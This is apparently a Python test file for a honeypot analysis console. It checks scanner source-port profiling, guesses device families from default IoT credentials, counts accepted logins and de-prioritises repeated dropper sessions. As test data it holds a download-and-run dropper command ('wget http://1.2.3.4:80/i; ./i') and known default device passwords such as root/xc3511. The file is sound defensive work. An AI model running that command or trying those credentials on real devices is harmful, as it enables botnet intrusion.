"""Source-port split by stack, device families from credentials, accepted logins, and the
lowered interest for a repeated dropper session."""

from flensburg.console.correlate import Correlator
from flensburg.console.intel import device_families
from flensburg.console.interest import assess

T = 1_800_000_000.0


def test_source_ports_split_crafted_from_kernel():
    corr = Correlator(10 ** 9)
    # Hand-crafted scanner SYNs (no options), spread over the whole range.
    for sp in (1111, 40000, 9000, 61000, 3000, 55000):
        corr.observe({"ip": "192.0.2.1", "t": T, "k": "syn", "a": "vps", "dp": 23, "sp": sp,
                      "d": {"ttl": 54, "window": 42425, "tcp_options": ""}}, T)
    # Real connections the kernel opened, ports climbing one after another.
    for sp in (40001, 40002, 40003, 40004, 40005, 40006):
        corr.observe({"ip": "192.0.2.1", "t": T, "k": "syn", "a": "vps", "dp": 23, "sp": sp,
                      "d": {"ttl": 54, "window": 5808, "tcp_options": "M1452,S,T,N,W1"}}, T)
    prof = corr.profile("192.0.2.1")
    assert prof["source_ports"]["habit"] == "random"  # the scanner, computed on crafted alone
    assert prof["source_ports_kernel"]["habit"] == "sequential"  # the kernel, kept apart


def test_device_families_from_credentials():
    fams = device_families([["root", "xc3511"], ["cht", "chtngpon"], ["draytek", "1234"]])
    assert "XiongMai DVR / IP camera" in fams
    assert any("GPON" in f for f in fams)
    assert any("DrayTek" in f for f in fams)
    assert device_families([["admin", "admin"]]) == []


def test_accepted_logins_counted():
    corr = Correlator(10 ** 9)
    corr.observe({"ip": "203.0.113.1", "t": T, "k": "session", "a": "vps", "dp": 23,
                  "d": {"commands": ["uname -a"], "logged_in": True,
                        "accepted": ["root", "xc3511"]}}, T)
    prof = corr.profile("203.0.113.1")
    assert prof["logins"] == 1
    assert prof["accepted"][0][:2] == ["root", "xc3511"]
    assert "XiongMai DVR / IP camera" in prof["targets"]


def test_repeated_dropper_session_is_quieter():
    drop = {"commands": ["wget http://1.2.3.4:80/i; ./i"], "logged_in": False}
    first = assess({"k": "session", "t": T, "d": drop, "ix": {"dropper": True}}, repeat=False)
    again = assess({"k": "session", "t": T, "d": drop, "ix": {"dropper": True}}, repeat=True)
    assert first[0] > again[0]  # the first look matters, the 392nd does not
    assert "repeat" in again[1] and "shell" not in again[1]
